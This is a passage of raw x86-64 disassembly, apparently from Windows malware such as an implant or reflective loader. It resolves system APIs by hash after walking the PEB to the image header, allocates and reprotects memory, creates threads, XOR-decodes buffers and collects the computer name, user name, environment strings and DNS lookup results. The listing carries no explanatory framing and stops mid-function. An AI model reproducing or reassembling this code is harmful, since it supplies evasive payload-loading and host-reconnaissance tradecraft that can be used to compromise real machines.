    mov qword ptr [r15 + 0x1f0], rax
.L1f0f:
    mov rcx, rax
.L1f12:
    call .L1800
.L1f17:
    mov rcx, qword ptr [r15 + 0x1f0]
.L1f1e:
    mov word ptr [r15 + 0x1f8], ax
.L1f26:
    call .L1430
.L1f2b:
    mov dword ptr [rsp + 0x20], 8
.L1f33:
    mov rcx, r15
.L1f36:
    lea r9, [r15 + 0x208]
.L1f3d:
    mov qword ptr [r15 + 0x200], rax
.L1f44:
    mov r8d, 9
.L1f4a:
    mov rdx, 0xfffffffffffffffe
.L1f51:
    mov qword ptr [rsp + 0x28], 0
.L1f5a:
    call .L3390
.L1f5f:
    test eax, eax
.L1f61:
    jne .L1b11
.L1f67:
    mov rcx, qword ptr [r15 + 0x208]
.L1f6e:
    test rcx, rcx
.L1f71:
    je .L1b11
.L1f77:
    movabs rax, 0x7fefffffffff
.L1f81:
    cmp rcx, rax
.L1f84:
    jle short .L1fcb
.L1f86:
    call .L13b0
.L1f8b:
    mov qword ptr [r15 + 0x208], rax
.L1f92:
    jmp .L1b11
.L1f97:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L1fa0:
    mov r8, qword ptr [r15]
.L1fa3:
    mov edx, 0x4403dbad   /* API hash 0x4403dbad -> RtlUserThreadStart */
.L1fa8:
    mov rcx, r15
.L1fab:
    call .Lf50
.L1fb0:
    mov qword ptr [r15 + 0xf0], rax
.L1fb7:
    mov rcx, rax
.L1fba:
    call .L13b0
.L1fbf:
    mov qword ptr [r15 + 0xf0], rax
.L1fc6:
    jmp .L1ae9
.L1fcb:
    mov r8, qword ptr [r15]
.L1fce:
    mov rcx, r15
.L1fd1:
    mov edx, 0x7d7f8ad8   /* API hash 0x7d7f8ad8 -> RtlInitializeResource */
.L1fd6:
    call .Lf50
.L1fdb:
    mov qword ptr [r15 + 0x208], rax
.L1fe2:
    mov rcx, rax
.L1fe5:
    jmp short .L1f86
.L1fe7:
    nop
.L1fe8:
    nop
.L1fe9:
    nop
.L1fea:
    nop
.L1feb:
    nop
.L1fec:
    nop
.L1fed:
    nop
.L1fee:
    nop
.L1fef:
    nop
.L1ff0:
    push rbp
.L1ff1:
    mov r10, rcx
.L1ff4:
    xor eax, eax
.L1ff6:
    mov ecx, 0x63
.L1ffb:
    mov rbp, rsp
.L1ffe:
    push r14
.L2000:
    push r13
.L2002:
    push r12
.L2004:
    push rdi
.L2005:
    push rsi
.L2006:
    push rbx
.L2007:
    and rsp, 0xfffffffffffffff0
.L200b:
    sub rsp, 0x520
.L2012:
    lea r12, [rsp + 0x200]
.L201a:
    mov rdi, r12
.L201d:
    rep stosq
.L2020:
    mov eax, edx
.L2022:
    mov qword ptr [rsp + 0x4e0], r10
.L202a:
    mov qword ptr [rsp + 0x4e8], rax
.L2032:
    mov qword ptr [rsp + 0x4f0], r8
.L203a:
    mov qword ptr [rsp + 0x4f8], r9
.L2042:
    call .L98
.L2047:
    mov qword ptr [rsp + 0x4d8], rax
.L204f:
    mov rdx, qword ptr gs:[0x60]
.L2058:
    movzx eax, byte ptr [rdx + 0xbc]
.L205f:
    and eax, 0x70
.L2062:
    cmp al, 0x70
.L2064:
    je .L24b0
.L206a:
    mov r8, qword ptr [rdx + 0x18]
.L206e:
    jmp short .L2074
.L2070:
    sub r8, 1
.L2074:
    cmp word ptr [r8], 0x5a4d   /* literal "MZ" */
.L207a:
    jne short .L2070
.L207c:
    movsxd rax, dword ptr [r8 + 0x3c]
.L2080:
    lea rdx, [rax - 0x40]
.L2084:
    cmp rdx, 0x3bf
.L208b:
    ja short .L2070
.L208d:
    cmp dword ptr [r8 + rax], 0x4550
.L2095:
    jne short .L2070
.L2097:
    mov edx, 0xce1f3910   /* API hash 0xce1f3910 -> NtProtectVirtualMemory */
.L209c:
    mov rcx, r12
.L209f:
    mov qword ptr [rsp + 0x200], r8
.L20a7:
    call .Lf50
.L20ac:
    mov r8d, 1
.L20b2:
    xor edx, edx
.L20b4:
    mov rcx, rax
.L20b7:
    mov qword ptr [rsp + 0x348], rax
.L20bf:
    call .L1800
.L20c4:
    mov rcx, qword ptr [rsp + 0x348]
.L20cc:
    mov word ptr [rsp + 0x350], ax
.L20d4:
    call .L1430
.L20d9:
    mov r8, qword ptr [rsp + 0x200]
.L20e1:
    mov edx, 0x6e2a0952   /* API hash 0x6e2a0952 -> NtFlushInstructionCache */
.L20e6:
    mov rcx, r12
.L20e9:
    mov qword ptr [rsp + 0x358], rax
.L20f1:
    call .Lf50
.L20f6:
    mov r8d, 1
.L20fc:
    xor edx, edx
.L20fe:
    mov rcx, rax
.L2101:
    mov qword ptr [rsp + 0x378], rax
.L2109:
    call .L1800
.L210e:
    mov rcx, qword ptr [rsp + 0x378]
.L2116:
    mov word ptr [rsp + 0x380], ax
.L211e:
    call .L1430
.L2123:
    mov r8, qword ptr [rsp + 0x200]
.L212b:
    mov edx, 0x7cd38ecb   /* API hash 0x7cd38ecb -> RtlFreeHeap */
.L2130:
    mov rcx, r12
.L2133:
    mov qword ptr [rsp + 0x388], rax
.L213b:
    call .Lf50
.L2140:
    mov r8, qword ptr [rsp + 0x200]
.L2148:
    mov edx, 0x451b6c4c   /* API hash 0x451b6c4c -> LdrGetDllHandleEx */
.L214d:
    mov rcx, r12
.L2150:
    mov qword ptr [rsp + 0x2c8], rax
.L2158:
    call .Lf50
.L215d:
    mov r8, qword ptr [rsp + 0x200]
.L2165:
    mov edx, 0x12e6f825   /* API hash 0x12e6f825 -> LdrGetProcedureAddress */
.L216a:
    mov rcx, r12
.L216d:
    mov qword ptr [rsp + 0x2e0], rax
.L2175:
    call .Lf50
.L217a:
    mov r8, qword ptr [rsp + 0x200]
.L2182:
    mov edx, 0x45fdbaf4   /* API hash 0x45fdbaf4 -> RtlExitUserThread */
.L2187:
    mov rcx, r12
.L218a:
    mov qword ptr [rsp + 0x2d8], rax
.L2192:
    call .Lf50
.L2197:
    mov r8d, 1
.L219d:
    mov edx, 0xfe6e3d5a   /* module-name hash 0xfe6e3d5a -> kernel32.dll */
.L21a2:
    xor ecx, ecx
.L21a4:
    mov qword ptr [rsp + 0x2c0], rax
.L21ac:
    mov qword ptr [rsp + 0x40], 0
.L21b5:
    mov qword ptr [rsp + 0x48], 0
.L21be:
    call .L1110
.L21c3:
    mov rcx, rax
.L21c6:
    mov qword ptr [rsp + 0x48], rax
.L21cb:
    call .L2c20
.L21d0:
    lea r9, [rsp + 0x40]
.L21d5:
    xor r8d, r8d
.L21d8:
    xor edx, edx
.L21da:
    add eax, eax
.L21dc:
    mov ecx, 1
.L21e1:
    mov word ptr [rsp + 0x40], ax
.L21e6:
    add eax, 2
.L21e9:
    mov word ptr [rsp + 0x42], ax
.L21ee:
    lea rax, [rsp + 0x208]
.L21f6:
    mov qword ptr [rsp + 0x20], rax
.L21fb:
    call qword ptr [rsp + 0x2e0]
.L2202:
    mov r8d, 1
.L2208:
    mov edx, 0xcff37e2f   /* module-name hash 0xcff37e2f -> kernelbase.dll */
.L220d:
    xor ecx, ecx
.L220f:
    mov qword ptr [rsp + 0x50], 0
.L2218:
    mov qword ptr [rsp + 0x58], 0
.L2221:
    call .L1110
.L2226:
    mov rcx, rax
.L2229:
    mov qword ptr [rsp + 0x58], rax
.L222e:
    call .L2c20
.L2233:
    lea r9, [rsp + 0x50]
.L2238:
    xor r8d, r8d
.L223b:
    xor edx, edx
.L223d:
    add eax, eax
.L223f:
    mov ecx, 1
.L2244:
    mov word ptr [rsp + 0x50], ax
.L2249:
    add eax, 2
.L224c:
    mov word ptr [rsp + 0x52], ax
.L2251:
    lea rax, [rsp + 0x210]
.L2259:
    mov qword ptr [rsp + 0x20], rax
.L225e:
    call qword ptr [rsp + 0x2e0]
.L2265:
    mov edx, 0x7c671   /* API hash 0x0007c671 -> CreateThread */
.L226a:
    mov rcx, r12
.L226d:
    mov r8, qword ptr [rsp + 0x208]
.L2275:
    call .Lf50
.L227a:
    mov rdx, qword ptr [rbp + 0x30]
.L227e:
    mov rcx, r12
.L2281:
    mov qword ptr [rsp + 0x278], rax
.L2289:
    call .L2ca0
.L228e:
    mov rdx, qword ptr [rax]
.L2291:
    mov rbx, rax
.L2294:
    test rdx, rdx
.L2297:
    jne .L25e0
.L229d:
    mov eax, dword ptr [rbx + 8]
.L22a0:
    test eax, eax
.L22a2:
    jne .L24bf
.L22a8:
    mov rcx, qword ptr [rsp + 0x4c0]
.L22b0:
    test rcx, rcx
.L22b3:
    je .L25ed
.L22b9:
    call .L2b90
.L22be:
    mov r13d, eax
.L22c1:
    mov rax, qword ptr [rsp + 0x4c0]
.L22c9:
    mov rdi, rax
.L22cc:
    mov rcx, qword ptr [rsp + 0x4d0]
.L22d4:
    mov edx, dword ptr [rsp + 0x4d0]
.L22db:
    mov r8d, dword ptr [rsp + 0x508]
.L22e3:
    mov dword ptr [rsp + 0x60], edx
.L22e7:
    mov esi, ecx
.L22e9:
    test r8d, r8d
.L22ec:
    je short .L2334
.L22ee:
    test rax, rax
.L22f1:
    je .L2656
.L22f7:
    mov rcx, qword ptr [rsp + 0x510]
.L22ff:
    mov dword ptr [rsp + 0x20], r13d
.L2304:
    mov r9, rdi
.L2307:
    mov rdx, rcx
.L230a:
    call .L200
.L230f:
    mov r8, qword ptr [rsp + 0x210]
.L2317:
    mov edx, 0xc5185ab8   /* 0xc5185ab8: unresolved API hash (used with export resolver) */
.L231c:
    mov rcx, r12
.L231f:
    call .Lf50
.L2324:
    mov qword ptr [rsp + 0x2b8], rax
.L232c:
    mov rax, qword ptr [rsp + 0x4c0]
.L2334:
    test rax, rax
.L2337:
    je short .L236e
.L2339:
    test r13d, r13d
.L233c:
    jle short .L236e
.L233e:
    lea r8d, [r13 - 1]
.L2342:
    mov rdx, rdi
.L2345:
    xor eax, eax
.L2347:
    xor r9d, r9d
.L234a:
    add r8, rdi
.L234d:
    jmp short .L235c
.L234f:
    nop
.L2350:
    movsxd rcx, eax
.L2353:
    add rdx, 1
.L2357:
    movzx esi, byte ptr [rsp + rcx + 0x60]
.L235c:
    add eax, 1
.L235f:
    xor byte ptr [rdx], sil
.L2362:
    cmp eax, 4
.L2365:
    cmove eax, r9d
.L2369:
    cmp rdx, r8
.L236c:
    jne short .L2350
.L236e:
    mov rcx, qword ptr [rsp + 0x4f0]
.L2376:
    mov dword ptr [rsp + 0x20], r13d
.L237b:
    mov r9, rdi
.L237e:
    mov r8d, dword ptr [rsp + 0x4f8]
.L2386:
    mov rdx, rcx
.L2389:
    call .L200
.L238e:
    mov rax, qword ptr [rsp + 0x4f8]
.L2396:
    cmp qword ptr [rsp + 0x4c0], 0
.L239f:
    mov rdx, qword ptr [rsp + 0x4f0]
.L23a7:
    je .L264c
.L23ad:
    lea rax, [rdx + rax - 8]
.L23b2:
    mov rdx, rbx
.L23b5:
    mov rcx, r12
.L23b8:
    mov qword ptr [rsp + 0x500], rax
.L23c0:
    call .L380
.L23c5:
    mov r8, qword ptr [rbx + 0x24]
.L23c9:
    xor edx, edx
.L23cb:
    mov rax, qword ptr gs:[0x30]
.L23d4:
    mov rax, qword ptr [rax + 0x60]
.L23d8:
    mov rcx, qword ptr [rax + 0x30]
.L23dc:
    call qword ptr [rsp + 0x2c8]
.L23e3:
    mov r8, qword ptr [rbx + 0x10]
.L23e7:
    xor edx, edx
.L23e9:
    mov rax, qword ptr gs:[0x30]
.L23f2:
    mov rax, qword ptr [rax + 0x60]
.L23f6:
    mov rcx, qword ptr [rax + 0x30]
.L23fa:
    call qword ptr [rsp + 0x2c8]
.L2401:
    mov r8, qword ptr [rbx + 0x3c]
.L2405:
    xor edx, edx
.L2407:
    mov rax, qword ptr gs:[0x30]
.L2410:
    mov rax, qword ptr [rax + 0x60]
.L2414:
    mov rcx, qword ptr [rax + 0x30]
.L2418:
    call qword ptr [rsp + 0x2c8]
.L241f:
    mov r8, qword ptr [rbx + 0x30]
.L2423:
    xor edx, edx
.L2425:
    mov rax, qword ptr gs:[0x30]
.L242e:
    mov rax, qword ptr [rax + 0x60]
.L2432:
    mov rcx, qword ptr [rax + 0x30]
.L2436:
    call qword ptr [rsp + 0x2c8]
.L243d:
    mov r8, rbx
.L2440:
    xor edx, edx
.L2442:
    mov rax, qword ptr gs:[0x30]
.L244b:
    mov rax, qword ptr [rax + 0x60]
.L244f:
    mov rcx, qword ptr [rax + 0x30]
.L2453:
    call qword ptr [rsp + 0x2c8]
.L245a:
    mov r8, qword ptr [rsp + 0x510]
.L2462:
    xor edx, edx
.L2464:
    mov rax, qword ptr gs:[0x30]
.L246d:
    mov rax, qword ptr [rax + 0x60]
.L2471:
    mov rcx, qword ptr [rax + 0x30]
.L2475:
    call qword ptr [rsp + 0x2c8]
.L247c:
    mov r8, qword ptr [rsp + 0x4c0]
.L2484:
    test r8, r8
.L2487:
    je .L2622
.L248d:
    mov rax, qword ptr gs:[0x30]
.L2496:
    mov rax, qword ptr [rax + 0x60]
.L249a:
    xor edx, edx
.L249c:
    mov rcx, qword ptr [rax + 0x30]
.L24a0:
    call qword ptr [rsp + 0x2c8]
.L24a7:
    xor ecx, ecx
.L24a9:
    call qword ptr [rsp + 0x2c0]
.L24b0:
    lea rsp, [rbp - 0x30]
.L24b4:
    pop rbx
.L24b5:
    pop rsi
.L24b6:
    pop rdi
.L24b7:
    pop r12
.L24b9:
    pop r13
.L24bb:
    pop r14
.L24bd:
    pop rbp
.L24be:
    ret
.L24bf:
    lea edx, [rax - 1]
.L24c2:
    cmp edx, 1
.L24c5:
    jbe .L26c7
.L24cb:
    cmp eax, 3
.L24ce:
    je .L2728
.L24d4:
    mov rdx, qword ptr [rbx + 0x10]
.L24d8:
    test rdx, rdx
.L24db:
    je .L22a8
.L24e1:
    mov ecx, dword ptr [rbx + 0xc]
.L24e4:
    test ecx, ecx
.L24e6:
    je short .L2505
.L24e8:
    xor eax, eax
.L24ea:
    jmp short .L24f4
.L24ec:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L24f0:
    mov rdx, qword ptr [rbx + 0x10]
.L24f4:
    xor byte ptr [rdx + rax], cl
.L24f7:
    mov ecx, dword ptr [rbx + 0xc]
.L24fa:
    add rax, 1
.L24fe:
    cmp ecx, eax
.L2500:
    ja short .L24f0
.L2502:
    mov eax, dword ptr [rbx + 8]
.L2505:
    cmp eax, 4
.L2508:
    je .L2836
.L250e:
    lea edx, [rax - 5]
.L2511:
    cmp edx, 1
.L2514:
    jbe .L27a5
.L251a:
    cmp eax, 7
.L251d:
    jne .L22a8
.L2523:
    mov r8, qword ptr [rsp + 0x208]
.L252b:
    mov edx, 0x1eb88720   /* API hash 0x1eb88720 -> GetEnvironmentStringsA */
.L2530:
    mov rcx, r12
.L2533:
    call .Lf50
.L2538:
    mov r8, qword ptr [rsp + 0x208]
.L2540:
    mov edx, 0x218882e6   /* API hash 0x218882e6 -> FreeEnvironmentStringsA */
.L2545:
    mov rcx, r12
.L2548:
    mov qword ptr [rsp + 0x268], rax
.L2550:
    call .Lf50
.L2555:
    mov qword ptr [rsp + 0x270], rax
.L255d:
    call qword ptr [rsp + 0x268]
.L2564:
    mov r13, rax
.L2567:
    test rax, rax
.L256a:
    je .L22a8
.L2570:
    cmp byte ptr [rax], 0
.L2573:
    mov rsi, rax
.L2576:
    jne short .L2592
.L2578:
    jmp short .L25cf
.L257a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2580:
    mov rcx, rsi
.L2583:
    call .L2b90
.L2588:
    lea rsi, [rsi + rax + 1]
.L258d:
    cmp byte ptr [rsi], 0
.L2590:
    je short .L25cf
.L2592:
    mov rdx, qword ptr [rbx + 0x10]
.L2596:
    mov rcx, rsi
.L2599:
    call .L2bc0
.L259e:
    mov rdi, rax
.L25a1:
    test rax, rax
.L25a4:
    je short .L2580
.L25a6:
    mov rcx, qword ptr [rbx + 0x10]
.L25aa:
    call .L2b90
.L25af:
    lea r14, [rdi + rax + 1]
.L25b4:
    mov rcx, r14
.L25b7:
    call .L2b90
.L25bc:
    mov rcx, r14
.L25bf:
    mov rdx, rax
.L25c2:
    call .L1900
.L25c7:
    mov qword ptr [rsp + 0x4c0], rax
.L25cf:
    mov rcx, r13
.L25d2:
    call qword ptr [rsp + 0x270]
.L25d9:
    jmp .L22a8
.L25de:
    .byte 0x66,0x90   /* nop */
.L25e0:
    mov rcx, r12
.L25e3:
    call .Ld50
.L25e8:
    jmp .L229d
.L25ed:
    mov rdx, qword ptr [rsp + 0x4f0]
.L25f5:
    mov rax, qword ptr [rsp + 0x4f8]
.L25fd:
    mov r13d, 8
.L2603:
    lea rcx, [rdx + rax - 8]
.L2608:
    mov edx, 8
.L260d:
    call .L1900
.L2612:
    mov rdi, rax
.L2615:
    mov rax, qword ptr [rsp + 0x4c0]
.L261d:
    jmp .L22cc
.L2622:
    mov rax, qword ptr gs:[0x30]
.L262b:
    mov rax, qword ptr [rax + 0x60]
.L262f:
    mov r8, rdi
.L2632:
    xor edx, edx
.L2634:
    mov rcx, qword ptr [rax + 0x30]
.L2638:
    call qword ptr [rsp + 0x2c8]
.L263f:
    mov r8, qword ptr [rsp + 0x4c0]
.L2647:
    jmp .L248d
.L264c:
    lea rax, [rdx + rax - 0x10]
.L2651:
    jmp .L23b2
.L2656:
    mov rax, qword ptr [rsp + 0x4f8]
.L265e:
    mov rdx, qword ptr [rsp + 0x4f0]
.L2666:
    lea r9, [rdx + rax - 8]
.L266b:
    test r13d, r13d
.L266e:
    jle short .L26ad
.L2670:
    lea r8d, [r13 - 1]
.L2674:
    mov rdx, r9
.L2677:
    xor eax, eax
.L2679:
    xor r10d, r10d
.L267c:
    add r8, r9
.L267f:
    jmp short .L2694
.L2681:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L2688:
    movsxd rcx, eax
.L268b:
    add rdx, 1
.L268f:
    movzx ecx, byte ptr [rsp + rcx + 0x60]
.L2694:
    add eax, 1
.L2697:
    xor byte ptr [rdx], cl
.L2699:
    cmp eax, 4
.L269c:
    cmove eax, r10d
.L26a0:
    cmp r8, rdx
.L26a3:
    jne short .L2688
.L26a5:
    mov r8d, dword ptr [rsp + 0x508]
.L26ad:
    mov rcx, qword ptr [rsp + 0x510]
.L26b5:
    mov dword ptr [rsp + 0x20], r13d
.L26ba:
    mov rdx, rcx
.L26bd:
    call .L200
.L26c2:
    jmp .L230f
.L26c7:
    mov r8, qword ptr [rsp + 0x208]
.L26cf:
    mov edx, 0xe1d4e82b   /* API hash 0xe1d4e82b -> GetComputerNameExA */
.L26d4:
    mov rcx, r12
.L26d7:
    call .Lf50
.L26dc:
    xor ecx, ecx
.L26de:
    mov edx, 0x104
.L26e3:
    mov qword ptr [rsp + 0x2a0], rax
.L26eb:
    call .L1900
.L26f0:
    mov dword ptr [rsp + 0x60], 0x104
.L26f8:
    xor ecx, ecx
.L26fa:
    cmp dword ptr [rbx + 8], 1
.L26fe:
    sete cl
.L2701:
    mov qword ptr [rsp + 0x4c0], rax
.L2709:
    mov rdx, rax
.L270c:
    lea r8, [rsp + 0x60]
.L2711:
    add ecx, 1
.L2714:
    call qword ptr [rsp + 0x2a0]
.L271b:
    mov rcx, qword ptr [rsp + 0x4c0]
.L2723:
    jmp .L22b0
.L2728:
    xor r8d, r8d
.L272b:
    lea rdx, [rsp + 0x60]
.L2730:
    mov rcx, r12
.L2733:
    mov byte ptr [rsp + 0x68], 0
.L2738:
    movabs rax, 0x3233697061766461   /* literal "advapi32" */
.L2742:
    mov qword ptr [rsp + 0x60], rax
.L2747:
    call .Lde0
.L274c:
    mov qword ptr [rsp + 0x218], rax
.L2754:
    mov r8, rax
.L2757:
    test rax, rax
.L275a:
    je .L22a8
.L2760:
    mov rcx, r12
.L2763:
    mov edx, 0x81b69007   /* API hash 0x81b69007 -> GetUserNameA */
.L2768:
    call .Lf50
.L276d:
    xor ecx, ecx
.L276f:
    mov edx, 0x104
.L2774:
    mov qword ptr [rsp + 0x230], rax
.L277c:
    call .L1900
.L2781:
    mov dword ptr [rsp + 0x38], 0x104
.L2789:
    lea rdx, [rsp + 0x38]
.L278e:
    mov qword ptr [rsp + 0x4c0], rax
.L2796:
    mov rcx, rax
.L2799:
    call qword ptr [rsp + 0x230]
.L27a0:
    jmp .L22a8
.L27a5:
    xor r8d, r8d
.L27a8:
    mov eax, 0x6970
.L27ad:
    lea rdx, [rsp + 0x60]
.L27b2:
    mov rcx, r12
.L27b5:
    mov dword ptr [rsp + 0x60], 0x61736e64   /* literal "dnsa" */
.L27bd:
    mov word ptr [rsp + 0x64], ax
.L27c2:
    mov byte ptr [rsp + 0x66], 0
.L27c7:
    call .Lde0
.L27cc:
    mov edx, 0xf9ca48e2   /* API hash 0xf9ca48e2 -> DnsQuery_A */
.L27d1:
    mov rcx, r12
.L27d4:
    mov r8, rax
.L27d7:
    mov qword ptr [rsp + 0x228], rax
.L27df:
    call .Lf50
.L27e4:
    mov r8, qword ptr [rsp + 0x228]
.L27ec:
    mov edx, 0x1d49c73a   /* API hash 0x1d49c73a -> DnsFree */
.L27f1:
    mov rcx, r12
.L27f4:
    mov qword ptr [rsp + 0x258], rax
.L27fc:
    call .Lf50
.L2801:
    cmp dword ptr [rbx + 8], 6
.L2805:
    mov r8, qword ptr [rbx + 0x10]
.L2809:
    mov rcx, r12
.L280c:
    mov qword ptr [rsp + 0x260], rax
.L2814:
    mov edx, 5
.L2819:
    mov eax, 0x10
.L281e:
    cmove edx, eax
.L2821:
    call .Le70
.L2826:
    mov qword ptr [rsp + 0x4c0], rax
.L282e:
    mov rcx, rax
.L2831:
    jmp .L22b0
.L2836:
    mov edx, 0x3233
.L283b:
    xor r8d, r8d
.L283e:
    mov rcx, r12
.L2841:
    mov byte ptr [rsp + 0x3e], 0
.L2846:
    mov word ptr [rsp + 0x3c], dx
.L284b:
    lea rdx, [rsp + 0x38]
.L2850:
    mov dword ptr [rsp + 0x38], 0x5f327377   /* literal "ws2_" */
.L2858:
    call .Lde0
.L285d:
    mov edx, 0x5470cdbf   /* API hash 0x5470cdbf -> WSAStartup */
.L2862:
    mov rcx, r12
.L2865:
    mov r8, rax
.L2868:
    mov qword ptr [rsp + 0x220], rax
.L2870:
    call .Lf50
.L2875:
    mov r8, qword ptr [rsp + 0x220]
.L287d:
    mov edx, 0x2d595d7c   /* API hash 0x2d595d7c -> WSACleanup; literal "|]Y-" */
.L2882:
    mov rcx, r12
.L2885:
    mov qword ptr [rsp + 0x238], rax
.L288d:
    call .Lf50
.L2892:
    mov r8, qword ptr [rsp + 0x220]
.L289a:
    mov edx, 0x33aefb42   /* API hash 0x33aefb42 -> gethostbyname */
.L289f:
    mov rcx, r12
.L28a2:
    mov qword ptr [rsp + 0x240], rax
.L28aa:
    call .Lf50
.L28af:
    mov r8, qword ptr [rsp + 0x220]
.L28b7:
    mov edx, 0xc8fb9a2c   /* API hash 0xc8fb9a2c -> inet_ntoa */
.L28bc:
    mov rcx, r12
.L28bf:
    mov qword ptr [rsp + 0x248], rax
.L28c7:
    call .Lf50
.L28cc:
    lea rdx, [rsp + 0x60]
.L28d1:
    mov ecx, 0x202
.L28d6:
    mov qword ptr [rsp + 0x250], rax
.L28de:
    call qword ptr [rsp + 0x238]
.L28e5:
    test eax, eax
.L28e7:
    jne short .L292c
.L28e9:
    mov rcx, qword ptr [rbx + 0x10]
.L28ed:
    call qword ptr [rsp + 0x248]
.L28f4:
    test rax, rax
.L28f7:
    je short .L292c
.L28f9:
    mov rax, qword ptr [rax + 0x18]
.L28fd:
    mov rax, qword ptr [rax]
.L2900:
    test rax, rax
.L2903:
    je short .L292c
.L2905:
    mov ecx, dword ptr [rax]
.L2907:
    call qword ptr [rsp + 0x250]
.L290e:
    mov rcx, rax
.L2911:
    mov r13, rax
.L2914:
    call .L2b90
.L2919:
    mov rcx, r13
.L291c:
    mov rdx, rax
.L291f:
    call .L1900
.L2924:
    mov qword ptr [rsp + 0x4c0], rax
.L292c:
    call qword ptr [rsp + 0x240]
.L2933:
    mov rcx, qword ptr [rsp + 0x4c0]
.L293b:
    jmp .L22b0
.L2940:
    push r13
.L2942:
    mov r13, r9
.L2945:
    push r12
.L2947:
    push rbp
.L2948:
    mov rbp, r8
.L294b:
    push rdi
.L294c:
    push rsi
.L294d:
    push rbx
.L294e:
    mov rbx, rdx
.L2951:
    sub rsp, 0x58
.L2955:
    mov r12, qword ptr [rsp + 0xb0]
.L295d:
    mov rdi, qword ptr [rsp + 0xb8]
.L2965:
    mov eax, dword ptr [r12 + 0x308]
.L296d:
    test eax, eax
.L296f:
    jne short .L2990
.L2971:
    cmp qword ptr [rbx], 0
.L2975:
    je .L2a30
.L297b:
    add rsp, 0x58
.L297f:
    pop rbx
.L2980:
    pop rsi
.L2981:
    pop rdi
.L2982:
    pop rbp
.L2983:
    pop r12
.L2985:
    pop r13
.L2987:
    ret
.L2988:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2990:
    mov rdx, qword ptr [r12 + 0x310]
.L2998:
    mov rsi, rcx
.L299b:
    mov r8d, 1
.L29a1:
    mov rcx, r12
.L29a4:
    call .Lde0
.L29a9:
    mov qword ptr [rsi], rax
.L29ac:
    mov rdx, rax
.L29af:
    movsxd rax, dword ptr [rax + 0x3c]
.L29b3:
    add rax, rdx
.L29b6:
    mov ecx, dword ptr [rax + 0x50]
.L29b9:
    mov r10d, dword ptr [rax + 0x2c]
.L29bd:
    mov eax, dword ptr [rax + 0x1c]
.L29c0:
    mov qword ptr [rdi + 0x68], r10
.L29c4:
    mov rdx, rcx
.L29c7:
    mov qword ptr [rdi + 0x60], rax
.L29cb:
    mov qword ptr [rdi + 0x58], rcx
.L29cf:
    mov qword ptr [rsp + 0x48], rcx
.L29d4:
    mov rcx, qword ptr [rsi]
.L29d7:
    call .L1900
.L29dc:
    mov qword ptr [rdi + 0x50], rax
.L29e0:
    mov rax, qword ptr [rsi]
.L29e3:
    test rax, rax
.L29e6:
    je short .L2971
.L29e8:
    mov qword ptr [rdi + 0x48], rax
.L29ec:
    lea rax, [rsp + 0x44]
.L29f1:
    mov r8, rsi
.L29f4:
    mov rcx, r12
.L29f7:
    mov qword ptr [rsp + 0x28], rax
.L29fc:
    lea r9, [rsp + 0x48]
.L2a01:
    mov rdx, 0xffffffffffffffff
.L2a08:
    mov dword ptr [rsp + 0x20], 4
.L2a10:
    mov dword ptr [rsp + 0x44], 0
.L2a18:
    call .L32a0
.L2a1d:
    test eax, eax
.L2a1f:
    jne short .L2a30
.L2a21:
    mov rax, qword ptr [rsi]
.L2a24:
    mov qword ptr [rbx], rax
.L2a27:
    test rax, rax
.L2a2a:
    jne .L297b
.L2a30:
    mov r8, qword ptr [r12]
.L2a34:
    mov edx, 0xdf411511   /* API hash 0xdf411511 -> NtAllocateVirtualMemory */
.L2a39:
    mov rcx, r12
.L2a3c:
    call .Lf50
.L2a41:
    xor edx, edx
.L2a43:
    mov r8d, 1
.L2a49:
    mov qword ptr [r12 + 0x160], rax
.L2a51:
    mov rcx, rax
.L2a54:
    call .L1800
.L2a59:
    mov rcx, qword ptr [r12 + 0x160]
.L2a61:
    mov word ptr [r12 + 0x168], ax
.L2a6a:
    call .L1430
.L2a6f:
    xor r9d, r9d
.L2a72:
    mov r8, rbp
.L2a75:
    mov rcx, r12
.L2a78:
    mov qword ptr [r12 + 0x170], rax
.L2a80:
    mov rdx, 0xffffffffffffffff
.L2a87:
    mov dword ptr [rsp + 0x30], 4
.L2a8f:
    mov dword ptr [rsp + 0x28], 0x3000
.L2a97:
    mov qword ptr [rsp + 0x20], r13
.L2a9c:
    call .L2f70
.L2aa1:
    test eax, eax
.L2aa3:
    jne .L297b
.L2aa9:
    mov rax, qword ptr [rbp]
.L2aad:
    mov qword ptr [rbx], rax
.L2ab0:
    add rsp, 0x58
.L2ab4:
    pop rbx
.L2ab5:
    pop rsi
.L2ab6:
    pop rdi
.L2ab7:
    pop rbp
.L2ab8:
    pop r12
.L2aba:
    pop r13
.L2abc:
    ret
.L2abd:
    nop
.L2abe:
    nop
.L2abf:
    nop
.L2ac0:
    xor r8d, r8d
.L2ac3:
    test rcx, rcx
.L2ac6:
    je short .L2b04
.L2ac8:
    movzx edx, byte ptr [rcx]
.L2acb:
    lea r9, [rcx + 1]
.L2acf:
    test dl, dl
.L2ad1:
    je short .L2b04
.L2ad3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L2ad8:
    mov ecx, edx
.L2ada:
    mov eax, edx
.L2adc:
    sar dl, 3
.L2adf:
    add r9, 1
.L2ae3:
    sar al, 6
.L2ae6:
    and ecx, 0xf
.L2ae9:
    and edx, 8
.L2aec:
    shl r8, 4
.L2af0:
    add eax, ecx
.L2af2:
    or edx, eax
.L2af4:
    movsx rax, dl
.L2af8:
    movzx edx, byte ptr [r9 - 1]
.L2afd:
    or r8, rax
.L2b00:
    test dl, dl
.L2b02:
    jne short .L2ad8
.L2b04:
    mov rax, r8
.L2b07:
    ret
.L2b08:
    nop
.L2b09:
    nop
.L2b0a:
    nop
.L2b0b:
    nop
.L2b0c:
    nop
.L2b0d:
    nop
.L2b0e:
    nop
.L2b0f:
    nop
.L2b10:
    test rcx, rcx
.L2b13:
    je short .L2b40
.L2b15:
    test rdx, rdx
.L2b18:
    je short .L2b40
.L2b1a:
    xor r9d, r9d
.L2b1d:
    test r8, r8
.L2b20:
    je short .L2b3a
.L2b22:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2b28:
    movzx eax, byte ptr [rdx + r9]
.L2b2d:
